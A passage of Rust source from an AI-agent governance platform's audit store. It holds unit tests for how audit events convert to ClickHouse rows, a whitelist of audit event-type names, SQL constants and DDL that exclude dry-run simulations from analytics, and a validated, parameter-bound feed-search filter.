        assert_eq!(stale_row.policy_hash, "observed-hash");
        assert_eq!(stale_row.decision_source, "local_pdp");

        // Events with no PDP context leave both columns as empty strings
        // (post cedar-observability merge: type changed from Option<String>
        // to String with empty-string-as-absent convention).
        let legacy = AuditEvent {
            event_type: AuditEventType::PolicyAllow,
            tenant_id: "tenant-legacy".into(),
            ..AuditEvent::default()
        };
        let legacy_row = ClickHouseAuditRow::from(&legacy);
        assert!(legacy_row.policy_hash.is_empty());
        assert!(legacy_row.decision_source.is_empty());
    }

    /// Y06: `pii_key_id` projects through the `AuditEvent →
    /// ClickHouseAuditRow` conversion and round-trips back via
    /// `TryFrom<ClickHouseAuditRow> for AuditEvent`. Confirms the masking-
    /// key fingerprint set by the SDK PII pipeline (Y05) survives the
    /// in-memory boundary that the ClickHouse client uses to build INSERT
    /// bodies, and the SELECT decoder restores `None` for legacy rows.
    #[test]
    fn clickhouse_row_carries_pii_key_id() {
        let mut ev = AuditEvent {
            event_type: AuditEventType::ToolCall,
            tenant_id: "tenant-y06".into(),
            agent_id: "agent-y06".into(),
            session_id: "session-y06".into(),
            actor: "agent:agent-y06".into(),
            tool: "lookup_customer".into(),
            resource: "customers".into(),
            outcome: "allow".into(),
            ..AuditEvent::default()
        };
        // 16 hex chars = SHA-256(secret)[:16]
        ev.pii_key_id = Some("a1b2c3d4e5f60718".into());

        let row = ClickHouseAuditRow::from(&ev);
        assert_eq!(row.pii_key_id.as_deref(), Some("a1b2c3d4e5f60718"));

        let round: AuditEvent = row.try_into().expect("row → event round-trip");
        assert_eq!(round.pii_key_id.as_deref(), Some("a1b2c3d4e5f60718"));

        // Defaults: a vanilla AuditEvent leaves `pii_key_id` as None
        // (no PII operation fired, or pre-Y06 emit site).
        let default_row = ClickHouseAuditRow::from(&AuditEvent::default());
        assert!(default_row.pii_key_id.is_none());
        let default_round: AuditEvent = default_row
            .try_into()
            .expect("default row → event round-trip");
        assert!(default_round.pii_key_id.is_none());
    }

    /// Y06: `pii_key_id` round-trips through serde JSON on the
    /// `AuditEvent` canonical struct with the documented
    /// `skip_serializing_if = "Option::is_none"` behavior — unbound events
    /// stay shaped exactly like pre-Y06 rows (no extra `null` key).
    #[test]
    fn audit_event_pii_key_id_serde_round_trip() {
        let mut ev = AuditEvent {
            event_type: AuditEventType::ToolCall,
            tenant_id: "t-y06".into(),
            ..AuditEvent::default()
        };
        ev.pii_key_id = Some("0123456789abcdef".into());

        let json = serde_json::to_value(&ev).expect("serialise");
        assert_eq!(json["pii_key_id"], "0123456789abcdef");

        let round: AuditEvent = serde_json::from_value(json).expect("deserialise");
        assert_eq!(round.pii_key_id.as_deref(), Some("0123456789abcdef"));

        // None → key absent from the serialised payload.
        let empty = AuditEvent::default();
        let empty_json = serde_json::to_value(&empty).expect("serialise");
        assert!(
            empty_json.get("pii_key_id").is_none(),
            "skip_serializing_if must drop pii_key_id when None"
        );
    }

    /// SUC-REWORK P3 — `user_tier` projects through
    /// `From<&AuditEvent> for ClickHouseAuditRow` (so it reaches the
    /// `audit_events.user_tier` column) and round-trips back via
    /// `TryFrom`. `None` collapses to the `LowCardinality(String) DEFAULT ''`
    /// empty string on the row and back to `None` on read; a populated tier
    /// (incl. the anonymous `no-login` fallback) survives unchanged.
    #[test]
    fn clickhouse_row_carries_user_tier() {
        let ev = AuditEvent {
            event_type: AuditEventType::LlmToolCallAllowed,
            tenant_id: "tenant-suc".into(),
            agent_id: "agent-suc".into(),
            user_id: Some("alice".into()),
            user_tier: Some("pro".into()),
            ..AuditEvent::default()
        };
        let row = ClickHouseAuditRow::from(&ev);
        assert_eq!(row.user_tier, "pro");
        let round: AuditEvent = row.try_into().expect("row → event round-trip");
        assert_eq!(round.user_tier.as_deref(), Some("pro"));

        // Anonymous `no-login` fallback survives the projection.
        let anon = AuditEvent {
            event_type: AuditEventType::LlmToolCallAllowed,
            tenant_id: "tenant-suc".into(),
            user_tier: Some("no-login".into()),
            ..AuditEvent::default()
        };
        let anon_row = ClickHouseAuditRow::from(&anon);
        assert_eq!(anon_row.user_tier, "no-login");

        // Defaults: vanilla AuditEvent → "" on the row → None on read.
        let default_row = ClickHouseAuditRow::from(&AuditEvent::default());
        assert_eq!(default_row.user_tier, "");
        let default_round: AuditEvent = default_row
            .try_into()
            .expect("default row → event round-trip");
        assert!(default_round.user_tier.is_none());
    }

    /// GOVERNED-CAPABILITY-LIFECYCLE Phase 4 W14 — `mcp_server_id` projects
    /// through `From<&AuditEvent> for ClickHouseAuditRow` (so it reaches the
    /// `audit_events.mcp_server_id` column) and round-trips back via `TryFrom`.
    /// `None` collapses to the `LowCardinality(String) DEFAULT ''` empty string
    /// on the row and back to `None` on read (non-MCP rows); a populated
    /// canonical server id survives unchanged.
    #[test]
    fn clickhouse_row_carries_mcp_server_id() {
        let ev = AuditEvent {
            event_type: AuditEventType::McpToolCall,
            tenant_id: "tenant-mcp".into(),
            agent_id: "agent-mcp".into(),
            mcp_server_id: Some("srv-canonical-123".into()),
            ..AuditEvent::default()
        };
        let row = ClickHouseAuditRow::from(&ev);
        assert_eq!(row.mcp_server_id, "srv-canonical-123");
        let round: AuditEvent = row.try_into().expect("row → event round-trip");
        assert_eq!(round.mcp_server_id.as_deref(), Some("srv-canonical-123"));

        // Defaults / non-MCP: vanilla AuditEvent → "" on the row → None on read.
        let default_row = ClickHouseAuditRow::from(&AuditEvent::default());
        assert_eq!(default_row.mcp_server_id, "");
        let default_round: AuditEvent = default_row
            .try_into()
            .expect("default row → event round-trip");
        assert!(default_round.mcp_server_id.is_none());
    }

    /// The four observability fields that were previously silently dropped
    /// (`operator_id`, `span_id`, `parent_span_id`,
    /// `risk_decomposition`) now round-trip through
    /// `From<&AuditEvent> for ClickHouseAuditRow`. Without this test, a
    /// regression of any of the four bindings would only surface on a live
    /// ClickHouse round-trip — which CI doesn't currently exercise.
    #[test]
    fn clickhouse_row_carries_new_observability_fields() {
        use agentum_core::models::audit::{
            AuditEventType, RiskComponent, RiskDecomposition, RiskSource,
        };

        let decomp = RiskDecomposition {
            total: 0.42,
            components: vec![RiskComponent {
                source: RiskSource::Policy,
                name: "policy:tool.deny".into(),
                score: 0.42,
                weight: 1.0,
                note: Some("rule_42".into()),
            }],
        };

        let mut ev = AuditEvent {
            event_type: AuditEventType::PolicyDeny,
            tenant_id: "tenant-pre-s2-01".into(),
            agent_id: "agent-x".into(),
            session_id: "session-x".into(),
            actor: "agent:agent-x".into(),
            tool: "search".into(),
            resource: "https://example.com".into(),
            outcome: "deny".into(),
            ..AuditEvent::default()
        };
        ev.operator_id = Some("op-uuid-123".into());
        ev.span_id = Some("0123456789abcdef".into());
        ev.parent_span_id = Some("fedcba9876543210".into());
        ev.risk_decomposition = Some(decomp.clone());

        let row = ClickHouseAuditRow::from(&ev);
        assert_eq!(row.operator_id.as_deref(), Some("op-uuid-123"));
        assert_eq!(row.span_id.as_deref(), Some("0123456789abcdef"));
        assert_eq!(row.parent_span_id.as_deref(), Some("fedcba9876543210"));

        // `risk_decomposition` is JSON-serialised on the row.
        let rd_json = row
            .risk_decomposition
            .as_deref()
            .expect("risk_decomposition must serialise to Some(json)");
        let parsed: RiskDecomposition =
            serde_json::from_str(rd_json).expect("row.risk_decomposition is valid JSON");
        assert!((parsed.total - decomp.total).abs() < f32::EPSILON);
        assert_eq!(parsed.components.len(), 1);
        assert_eq!(parsed.components[0].name, decomp.components[0].name);

        // Defaults: a vanilla AuditEvent leaves all four as None.
        let default_row = ClickHouseAuditRow::from(&AuditEvent::default());
        assert!(default_row.operator_id.is_none());
        assert!(default_row.span_id.is_none());
        assert!(default_row.parent_span_id.is_none());
        assert!(default_row.risk_decomposition.is_none());
    }

    /// The three governing-revision attribution fields
    /// (`governing_revision_id`, `governing_revision_hash`,
    /// `acl_resolver_resolved_at`) project through
    /// `From<&AuditEvent> for ClickHouseAuditRow`. The pure projection is
    /// covered here; the on-disk round-trip against ClickHouse lives in
    /// `tests/governing_revision_id.rs` (CH-gated).
    ///
    /// The parity macro is a compile-time guard
    /// (see the `assert_audit_event_clickhouse_parity!` block above —
    /// removing any of these three columns from either struct makes the
    /// workspace fail to build); this test covers the projection side.
    #[test]
    fn clickhouse_row_carries_governing_revision_fields() {
        use agentum_core::models::audit::AuditEventType;
        use chrono::TimeZone;

        let rev_id = uuid::Uuid::new_v4();
        let rev_hash = "0".repeat(64); // SHA-256 hex-string shape; content not validated here.
                                       // Microsecond-precision wall clock — `DateTime64(6)` carries this on disk.
        let resolved_at = chrono::Utc
            .timestamp_micros(1_725_000_123_456_789)
            .single()
            .expect("static micros must convert to a single DateTime");

        let mut ev = AuditEvent {
            event_type: AuditEventType::PolicyAllow,
            tenant_id: "tenant-s2-a04".into(),
            agent_id: "agent-y".into(),
            session_id: "session-y".into(),
            actor: "agent:agent-y".into(),
            tool: "search".into(),
            resource: "https://example.com".into(),
            outcome: "allow".into(),
            ..AuditEvent::default()
        };
        ev.governing_revision_id = Some(rev_id);
        ev.governing_revision_hash = Some(rev_hash.clone());
        ev.acl_resolver_resolved_at = Some(resolved_at);

        let row = ClickHouseAuditRow::from(&ev);
        assert_eq!(row.governing_revision_id, Some(rev_id));
        assert_eq!(
            row.governing_revision_hash.as_deref(),
            Some(rev_hash.as_str())
        );
        // `DateTime<Utc>` → `i64` micros via `timestamp_micros()`. The
        // ClickHouse-side column is `DateTime64(6)` which stores raw
        // microsecond integers; verifying the i64 here pins the encoding
        // convention so a future swap to seconds/millis fails loudly.
        assert_eq!(
            row.acl_resolver_resolved_at,
            Some(resolved_at.timestamp_micros())
        );

        // Defaults: a vanilla AuditEvent leaves all three as None.
        let default_row = ClickHouseAuditRow::from(&AuditEvent::default());
        assert!(default_row.governing_revision_id.is_none());
        assert!(default_row.governing_revision_hash.is_none());
        assert!(default_row.acl_resolver_resolved_at.is_none());
    }

    /// `AuditEvent { ..Default::default() }` still
    /// compiles after the struct gained three new fields. The
    /// `#[serde(default)]` on each field also keeps older JSON payloads
    /// deserialising; this test exercises the Rust-side ergonomic
    /// guarantee (struct literal with `..` spread).
    #[test]
    fn audit_event_default_spread_still_compiles_after_s2_a04() {
        use agentum_core::models::audit::AuditEventType;
        // The literal must compile AND produce the documented None defaults.
        let ev = AuditEvent {
            event_type: AuditEventType::SessionStarted,
            tenant_id: "tenant-spread".into(),
            ..AuditEvent::default()
        };
        assert!(ev.governing_revision_id.is_none());
        assert!(ev.governing_revision_hash.is_none());
        assert!(ev.acl_resolver_resolved_at.is_none());
    }

    /// Older JSON payloads that do
    /// not carry the three new fields still deserialise cleanly into the
    /// current `AuditEvent`. `#[serde(default)]` provides the None
    /// fallbacks; without it, DLQ replays and historical wire payloads
    /// would 500.
    #[test]
    fn audit_event_deserialises_without_s2_a04_fields() {
        // Minimal-but-valid JSON: every required-without-default field is
        // present, the three new ones are absent.
        let json = serde_json::json!({
            "event_id": uuid::Uuid::nil(),
            "event_type": "policy_allow",
            "log_timestamp": "1970-01-01T00:00:00Z",
            "ts": "2026-05-30T00:00:00Z",
            "tenant_id": "t",
            "agent_id": "a",
            "session_id": "s",
            "actor": "agent:a",
            "tool": "t",
            "resource": "r",
            "outcome": "allow",
            "rule_id": null,
            "risk_score": 0.0,
            "detail": {},
        });
        let ev: AuditEvent = serde_json::from_value(json)
            .expect("pre-S2-A04 JSON payload must deserialise without the three new fields");
        assert!(ev.governing_revision_id.is_none());
        assert!(ev.governing_revision_hash.is_none());
        assert!(ev.acl_resolver_resolved_at.is_none());
    }

    // ── `AuditEvent.dimensions` → `dim_overflow` projection ──────
    //
    // These tests pin the contract documented at the top of
    // `crates/agentum-audit/src/store.rs` (`ClickHouseAuditRow.dim_overflow`).
    // The wire-format round-trip against a real
    // ClickHouse Map column lives in `tests/dim_overflow_write.rs`
    // (CH-gated integration test); these inline tests cover the pure
    // projection logic.

    use agentum_core::models::audit::DimensionValue;

    fn ev_with_dims(
        tenant_id: &str,
        dims: std::collections::BTreeMap<String, DimensionValue>,
    ) -> AuditEvent {
        AuditEvent {
            tenant_id: tenant_id.to_string(),
            event_type: AuditEventType::PolicyAllow,
            dimensions: dims,
            ..AuditEvent::default()
        }
    }

    #[test]
    fn dim_overflow_projects_string_dimensions_in_btreemap_order() {
        let mut dims = std::collections::BTreeMap::new();
        // Insert out of alphabetical order to prove BTreeMap iteration is
        // alphabetic, not insertion-order.
        dims.insert("env".into(), DimensionValue::String("prod".into()));
        dims.insert("account_id".into(), DimensionValue::String("acme".into()));
        let row = ClickHouseAuditRow::from(&ev_with_dims("tenant-a", dims));
        assert_eq!(
            row.dim_overflow,
            vec![
                ("account_id".to_string(), "acme".to_string()),
                ("env".to_string(), "prod".to_string()),
            ],
            "BTreeMap iterates alphabetically; projection must preserve that order",
        );
    }

    #[test]
    fn dim_overflow_drops_null_dimension_values() {
        let mut dims = std::collections::BTreeMap::new();
        dims.insert("a".into(), DimensionValue::String("x".into()));
        dims.insert("b".into(), DimensionValue::Null);
        dims.insert("c".into(), DimensionValue::String("y".into()));
        let row = ClickHouseAuditRow::from(&ev_with_dims("tenant-a", dims));
        // 2 entries, not 3: `b: Null` is DROPPED (not encoded as empty
        // string). Map keys cannot map to NULL in ClickHouse, and we
        // intentionally preserve the "absent" vs "present-but-empty"
        // distinction.
        assert_eq!(row.dim_overflow.len(), 2);
        let keys: Vec<&str> = row.dim_overflow.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(keys, vec!["a", "c"]);
        assert!(!keys.contains(&"b"));
    }

    #[test]
    fn dim_overflow_empty_when_no_dimensions() {
        let row =
            ClickHouseAuditRow::from(&ev_with_dims("tenant-a", std::collections::BTreeMap::new()));
        assert!(row.dim_overflow.is_empty());
    }

    #[test]
    fn dim_overflow_btreemap_iteration_is_alphabetic() {
        // Stronger version of the first test: 5 keys inserted in shuffled
        // order, assert strict pairwise ordering on output.
        let mut dims = std::collections::BTreeMap::new();
        for k in ["zulu", "alpha", "mike", "bravo", "yankee"] {
            dims.insert(k.into(), DimensionValue::String(k.to_uppercase()));
        }
        let row = ClickHouseAuditRow::from(&ev_with_dims("tenant-a", dims));
        for w in row.dim_overflow.windows(2) {
            assert!(
                w[0].0 < w[1].0,
                "dim_overflow must be sorted by key (got {} >= {})",
                w[0].0,
                w[1].0
            );
        }
        // Sanity: 5 entries, no drops (all were String).
        assert_eq!(row.dim_overflow.len(), 5);
    }

    #[tokio::test]
    async fn postgres_fallback_warn_dedups_per_tenant() {
        // Reset the process-global dedup set so this test doesn't depend on
        // ordering with other tests that may touch it. Mirrors the
        // `reset_dimension_collision_seen` pattern in `agentum-authz`.
        super::reset_postgres_dimension_drop_warned();

        let tenant = format!("tenant-{}", uuid::Uuid::new_v4().simple());
        assert!(
            !super::is_postgres_dimension_drop_warned(&tenant),
            "fresh tenant must not be in the dedup set"
        );

        // Two calls with non-empty dimensions for the same tenant must produce
        // exactly ONE "seen" entry. We exercise the helper directly because
        // the actual `DbAuditStore::write_batch` path requires a live
        // Postgres connection; the dedup contract is the load-bearing thing.
        super::warn_postgres_drops_dimensions(&tenant, 3);
        assert!(super::is_postgres_dimension_drop_warned(&tenant));

        // Calling again is a no-op (idempotent insert into the DashMap).
        super::warn_postgres_drops_dimensions(&tenant, 3);
        assert!(super::is_postgres_dimension_drop_warned(&tenant));

        // A different tenant gets its own slot — dedup key is `tenant_id`,
        // not a global flag.
        let other = format!("tenant-{}", uuid::Uuid::new_v4().simple());
        assert!(!super::is_postgres_dimension_drop_warned(&other));
        super::warn_postgres_drops_dimensions(&other, 1);
        assert!(super::is_postgres_dimension_drop_warned(&other));
    }
}

/// Tenant-wide ClickHouse materialised column cap. Beyond
/// this, additional agents in the same tenant cannot install schemas
/// with new dimensions without per-agent ClickHouse partitioning.
/// Per-agent cap stays at 24.
pub const TENANT_COLUMN_BUDGET_CAP: usize = 64;

/// Whitelist of all valid `AuditEventType` snake_case names.
/// Single source of truth used by both `query()` and `count()` to validate
/// the `event_type` filter parameter before interpolating into SQL.
const VALID_EVENT_TYPES: &[&str] = &[
    "agent_registered",
    "session_started",
    "session_ended",
    "auth_failed",
    "policy_allow",
    "policy_deny",
    "capability_exceeded",
    "data_redacted",
    "state_transition",
    "emergency_revocation",
    "credential_rotated",
    "shadow_detected",
    "approval_requested",
    "approval_granted",
    "approval_denied",
    "policy_updated",
    "agent_updated",
    // ENT-1 — operator lifecycle actions now emit durable audit; the audit-UI
    // event_type filter must accept them or filtering by these 400s (mirrors
    // the R33 `capability_toggled` addition). `AuditEventType::{UserProvisioned,
    // UserDeprovisioned, UserModified, PasswordChanged}` Display to these.
    "user_provisioned",
    "user_deprovisioned",
    "user_modified",
    "password_changed",
    "mcp_tool_call",
    "mcp_tool_deny",
    "tool_call",
    // F-49 — present in `AGENT_OVERVIEW_EVENT_TYPES` (the agent-plane audit
    // overview's `by_kind` fan-out); without this entry every `/audit/counts`
    // call on an agent-kind project with a `tool_call_blocked` event 400s
    // ("unknown event_type: tool_call_blocked") and the whole counts response
    // dies. `AuditEventType::ToolCallBlocked` Displays to this string.
    "tool_call_blocked",
    "tool_start",
    "tool_end",
    "tool_error",
    "policy_check",
    "credential_issued",
    "credential_revoked",
    "credential_read",
    "llm_call",
    "llm_end",
    "llm_error",
    "chain_start",
    "chain_end",
    "chain_error",
    "groupchat_message",
    "assistant_run_poll",
    "assistant_run_end",
    "session_start",
    "session_end",
    "prompt_near_duplicate",
    "prompt_injection_detected",
    "llm_tool_call_allowed",
    "llm_tool_call_blocked",
    "llm_tool_call_observed",
    // R22 reverse-proxy held an in-flight LLM request pending HITL approval
    // (`@advice("require_hitl")`). Emitted by the PDP proxy; without this
    // whitelist entry the event was rejected at ingest and never reached the
    // audit trail.
    "llm_hitl_hold",
    "tool_schema_filtered",
    "device_enrolled",
    // Transition events emitted by the 5-min
    // device-state sweep + the launcher heartbeat handler.
    "device_silent",
    "device_recovered",
    "device_policy_stale",
    "device_version_drift",
    // R16/R17 — endpoint audit chain gap recorded / chain reset by an operator.
    "device_audit_chain_gap",
    "device_audit_chain_reset",
    "llm_request_scanned",
    // SDK recorded an outbound LLM prompt for behavior analytics.
    // Emitted by `POST /sdk/observe-prompt`. Carries full prompt content
    // (truncated per-message), provider/model/params, tools_advertised, and
    // per-user/session attribution in `detail`; plaintext columns
    // `session_id`, `user_id`, `request_id` are surfaced for analytics.
    "llm_prompt_observed",
    // HTTP-middleware lifecycle events from the
    // SDK-wrapped FastAPI / Express middlewares. Distinct from `llm_call`
    // because non-LLM HTTP requests (health, /docs, CRUD) are also tracked.
    "request_start",
    "request_end",
    "request_denied",
    "webhook_receive",
    "mcp_server_registered",
    "mcp_server_updated",
    "mcp_server_deleted",
    "mcp_access_granted",
    "mcp_access_revoked",
    "policy_deleted",
    "policy_inline_loaded",
    "policies_reloaded",
    "policy_proposed",
    "policy_proposal_approved",
    "policy_proposal_rejected",
    "api_key_minted",
    "api_key_revoked",
    "api_key_rotated",
    // SuperAdmin forced a JWKS cache eviction.
    "jwks_refreshed",
    // Single bulk-onboarding summary event.
    "bootstrap_completed",
    // SaaS self-service tenant signup succeeded.
    "tenant_signup",
    // Outbound per-tenant proposal webhook delivery outcome.
    "webhook_delivered",
    "webhook_delivery_failed",
    // OAuth client-credentials refresh for an MCP
    // server failed past the grace window. Gateway returns 503.
    "mcp_token_refresh_failed",
    // Fetch from external secrets manager for an MCP
    // server failed past the grace window. Gateway returns 503.
    "mcp_credential_fetch_failed",
    // Per-tenant audit HMAC salt and DEK rotated.
    "tenant_audit_keys_rotated",
    // Admin used `X-Agentum-Audit-Raw: true` to skip
    // SDK-detail PII sanitization on `POST /audit/ingest[/batch]`.
    "audit_raw_bypass",
    // Tenant activated/changed compliance profile.
    "compliance_profile_activated",
    // Tenant created / updated / deleted a custom
    // field classification rule.
    "classification_rule_created",
    "classification_rule_updated",
    "classification_rule_deleted",
    // Tiered retention engine moved events from hot→cold
    // or cleaned up expired cold files.
    "retention_tier_transition",
    // Admin exported all data Agentum holds about a
    // subject (GDPR Article 15 / 20). Payload carries the HMAC of the
    // subject identifier, never the plaintext.
    "data_subject_export",
    // Admin scheduled a GDPR Article 17 erasure; sweeper
    // will rewrite the subject's identifying columns to `[ERASED]` once
    // the grace window expires.  Payload carries only the HMAC.
    "data_subject_erasure_requested",
    // Erasure sweeper rewrote a subject's identifying
    // columns to `[ERASED]`.  Emitted once per erasure row, not per event.
    "data_subject_erased",
    // Admin opened a breach-investigation report. Detail
    // carries aggregate counts + a principals_hash; plaintext principals
    // are never written.
    "breach_investigation_opened",
    // Anomaly-detection engine alerts. Each rule maps to a
    // distinct event_type so tenants can subscribe selectively via
    // `tenant_webhooks.event_types`.  `actor` is `system:anomaly_detector`.
    "anomaly_auth_spike",
    "anomaly_new_geo",
    "anomaly_off_hours",
    "anomaly_bulk_access",
    "anomaly_privilege_escalation",
    "anomaly_audit_dump",
    "anomaly_policy_change_storm",
    "anomaly_config_tamper",
    // GitOps bundle was pulled + applied.
    "bundle_applied_from_commit",
    // Operator accessed audit data; the meta-event
    // emitted by every read endpoint (incl. /audit, /audit/incident-snapshots,
    // POST /superadmin/flight-recorder/{flush,dlq/retry}). Required in
    // the filter whitelist so the Flight Recorder UI's admin-history
    // and OperationalAlerts panels can use `event_type=audit_accessed`
    // and `event_type=operational_alert` filters.
    "audit_accessed",
    // Internal audit-pipeline alert (e.g. critical-event drop on
    // saturated subscriber). Surfaced on the Flight Recorder page;
    // missing from the whitelist meant the UI's filter returned 400.
    "operational_alert",
    // PDP provenance + staleness signals. Required in the whitelist
    // so the audit UI can filter events by these new types.
    "local_pdp_decision",
    "local_pdp_stale",
    // Capability toggle (operator change-control). Whitelisted so the
    // audit UI can filter capability-toggle events by type (R33).
    "capability_toggled",
    // U2 / AUD-1 — operator "Test a command" dry runs; hidden from the
    // default feeds, filterable by type.
    "policy_simulated",
];

/// U2 / AUD-1 — event type of an operator's read-only policy dry run.
pub const POLICY_SIMULATED_EVENT_TYPE: &str = "policy_simulated";

/// U2 / AUD-1 — `tool` column of a simulate-shell audit row. Rows written
/// before U2 carried `event_type = state_transition` with this tool, so the
/// feed hides them by tool as well as by type.
pub const SIMULATE_SHELL_AUDIT_TOOL: &str = "endpoint_simulate_shell";

/// U2 fix round 1 — ClickHouse predicate that drops "Test a command" dry runs
/// (new `policy_simulated` rows and legacy simulate-shell `state_transition`
/// rows, matched by `tool`) from deny-rate / posture / tool-risk aggregates
/// and their denominators. A dry run enforced nothing, so it must never
/// count as a deny or an event. Constant literals only.
pub const CH_NOT_SIMULATION: &str =
    "NOT (event_type = 'policy_simulated' OR tool = 'endpoint_simulate_shell')";

/// Postgres/SQLite form of [`CH_NOT_SIMULATION`] (columns are nullable there).
pub const SQL_NOT_SIMULATION: &str = "NOT (COALESCE(event_type,'') = 'policy_simulated' \
     OR COALESCE(tool,'') = 'endpoint_simulate_shell')";

/// Backing `AggregatingMergeTree` for the hourly analytics MV.
pub const AUDIT_HOURLY_MV_TABLE_DDL: &str = "CREATE TABLE IF NOT EXISTS audit_hourly_mv (
    hour        DateTime,
    tenant_id   LowCardinality(String),
    agent_id    String,
    event_type  LowCardinality(String),
    events      AggregateFunction(count),
    avg_risk    AggregateFunction(avg, Float32),
    denies      AggregateFunction(countIf, UInt8)
) ENGINE = AggregatingMergeTree()
PARTITION BY toYYYYMM(hour)
ORDER BY (tenant_id, hour, agent_id, event_type)
TTL hour + INTERVAL 365 DAY";

/// Name of the original (unfiltered) fill view, dropped by
/// `ensure_analytics_schema` once the filtered one exists.
pub const AUDIT_HOURLY_MV_FILL_LEGACY: &str = "audit_hourly_mv_fill";

/// U2 fix round 2 — current fill view: like the legacy one, but dry runs
/// ([`CH_NOT_SIMULATION`]) are never aggregated, so MV-backed alert rules
/// and dashboards never count them as events or denies.
pub const AUDIT_HOURLY_MV_FILL: &str = "audit_hourly_mv_fill_v2";

/// DDL of the current fill view (idempotent).
pub fn audit_hourly_mv_fill_ddl() -> String {
    format!(
        "CREATE MATERIALIZED VIEW IF NOT EXISTS {AUDIT_HOURLY_MV_FILL}
         TO audit_hourly_mv AS
         SELECT
             toStartOfHour(ts) AS hour,
             tenant_id,
             agent_id,
             event_type,
             countState()                     AS events,
             avgState(risk_score)             AS avg_risk,
             -- F-14: canonical 'blocked'.
             countIfState(outcome = 'blocked') AS denies
         FROM audit_events
         WHERE {CH_NOT_SIMULATION}
         GROUP BY hour, tenant_id, agent_id, event_type"
    )
}

/// U2 / AUD-2 — upper bound (in characters) on a free-text feed search.
pub const MAX_FEED_SEARCH_CHARS: usize = 128;

/// U2 — ClickHouse `max_execution_time` (seconds) for a free-text feed
/// search, so a broad substring scan can never pin the server.
const FEED_SEARCH_MAX_EXECUTION_SECS: u32 = 15;

/// Rows scanned by the in-memory default `count_refined` (stub stores only).
const DEFAULT_REFINE_SCAN_CAP: u32 = 10_000;

/// U2 (AUD-1 / AUD-2) — refinements the operator audit feeds apply on top of
/// the positional [`AuditStore::query`] / [`AuditStore::count`] filters.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct AuditFeedRefine {
    /// Hide "Test a command" dry runs (`event_type = policy_simulated`, or a
    /// legacy row whose `tool` is [`SIMULATE_SHELL_AUDIT_TOOL`]).
    pub hide_simulations: bool,
    /// Case-insensitive substring search over the row's plaintext columns
    /// (`event_type`, `tool`, `resource`, `outcome`, `actor`, `agent_id`,
    /// `user_email`) and its `detail` JSON. Always a bound parameter, never
    /// interpolated. At most [`MAX_FEED_SEARCH_CHARS`] characters.
    pub text: Option<String>,
}

impl AuditFeedRefine {
    /// `true` when the refinement adds no predicate.
    pub fn is_noop(&self) -> bool {
        !self.hide_simulations && self.text.is_none()
    }

    /// Reject an over-long or control-character search term.
    pub fn validate(&self) -> Result<(), AgentumError> {
        if let Some(t) = &self.text {
            if t.chars().count() > MAX_FEED_SEARCH_CHARS {
                return Err(AgentumError::AuditQuery(format!(
                    "search text longer than {MAX_FEED_SEARCH_CHARS} characters"
                )));
            }
            if t.trim().is_empty() || t.chars().any(char::is_control) {
                return Err(AgentumError::AuditQuery("invalid search text".to_string()));
            }
        }
        Ok(())
    }

    /// `true` when `e` is a simulate-shell dry run (new or legacy shape).
    pub fn is_simulation(e: &AuditEvent) -> bool {
        e.event_type == agentum_core::models::audit::AuditEventType::PolicySimulated
            || e.tool == SIMULATE_SHELL_AUDIT_TOOL
    }

    /// In-memory form of the predicate (default trait impls only).
    pub fn matches(&self, e: &AuditEvent) -> bool {
        if self.hide_simulations && Self::is_simulation(e) {
            return false;
        }
        if let Some(t) = &self.text {
            let needle = t.to_lowercase();
            let hay = format!(
                "{} {} {} {} {} {} {} {}",
                e.event_type,
                e.tool,
                e.resource,
                e.outcome,
                e.actor,
                e.agent_id,
                e.user_email.as_deref().unwrap_or_default(),
                e.detail
            )
            .to_lowercase();
            if !hay.contains(&needle) {
                return false;
            }
        }
        true
    }
}

/// U2 — ClickHouse predicates for an [`AuditFeedRefine`]. Returns the
/// conditions to AND in and the free-text value to `.bind()` for the single
/// `?` placeholder the text predicate carries (bind it after every earlier
/// placeholder). Only constant literals are interpolated.
fn ch_feed_refine_conditions(
    refine: &AuditFeedRefine,
) -> Result<(Vec<String>, Option<String>), AgentumError> {
    refine.validate()?;
    let mut conds = Vec::new();
    if refine.hide_simulations {
        conds.push(format!(
            "NOT (event_type = '{POLICY_SIMULATED_EVENT_TYPE}' OR tool = '{SIMULATE_SHELL_AUDIT_TOOL}')"
        ));
    }
    let text = refine.text.clone();
    if text.is_some() {
        conds.push(
            "positionCaseInsensitiveUTF8(concat(event_type, ' ', tool, ' ', resource, ' ', \
             outcome, ' ', actor, ' ', agent_id, ' ', ifNull(user_email, ''), ' ', detail), ?) > 0"
                .to_string(),
        );
    }
    Ok((conds, text))
}

/// U2 — `SETTINGS` suffix bounding a free-text feed search; empty otherwise.
fn ch_feed_refine_settings(refine: &AuditFeedRefine) -> String {
    if refine.text.is_some() {
        format!(" SETTINGS max_execution_time = {FEED_SEARCH_MAX_EXECUTION_SECS}")
    } else {
        String::new()
    }
}

/// R99 — the operator-feed filter set the project audit list
/// (`GET /workspaces/:ws/projects/:p/audit`) applies, as one value.
///
/// [`AuditStore::count_refined`] and [`AuditStore::query_timeline_refined`]
/// both build their ClickHouse `WHERE` from this through
/// [`ch_refined_conditions`], so the pressure-map timeline counts exactly the
/// rows the list's `total` counts. Field semantics match the positional
/// `count_refined` arguments one-for-one; `None` / empty slice = no predicate.
#[derive(Debug, Clone, Copy, Default)]
pub struct AuditRefinedFilter<'a> {
    pub tenant_id: Option<&'a str>,
    pub agent_id: Option<&'a str>,
    pub event_type: Option<&'a str>,
    pub event_types: &'a [String],
    pub from: Option<DateTime<Utc>>,
    pub to: Option<DateTime<Utc>>,
    pub user_email: Option<&'a str>,
    pub user_trust: Option<&'a str>,
    pub resource_id: Option<&'a str>,
    pub tool: Option<&'a str>,
    pub tool_patterns: &'a [String],
    pub workspace_id: Option<&'a str>,
    pub project_id: Option<&'a str>,
    /// V01a dimension filters (`dim_<key> = ?`, bound). `None` = none.
    pub dim: Option<&'a HashMap<String, String>>,
    /// Operator project allowlist; empty = no narrowing.
    pub allowed_projects: &'a [String],
    pub decision_source: Option<&'a str>,
    pub turn_id: Option<&'a str>,
    pub agent_user_id: Option<&'a str>,
    pub session_id: Option<&'a str>,
    pub mcp_server_id: Option<&'a str>,
    pub user_tier: Option<&'a str>,
    /// U2 refinements (dry-run hiding + bound free text). `None` = no-op.
    pub refine: Option<&'a AuditFeedRefine>,
}

/// R99 — facets the audit console applies on top of the list filters
/// (search tokens `agent:` / `outcome:` / `risk:` and the multi-select
/// FacetRail agents / outcomes / risk bands). Only the timeline aggregate
/// takes them; the list keeps applying them to its page client-side.
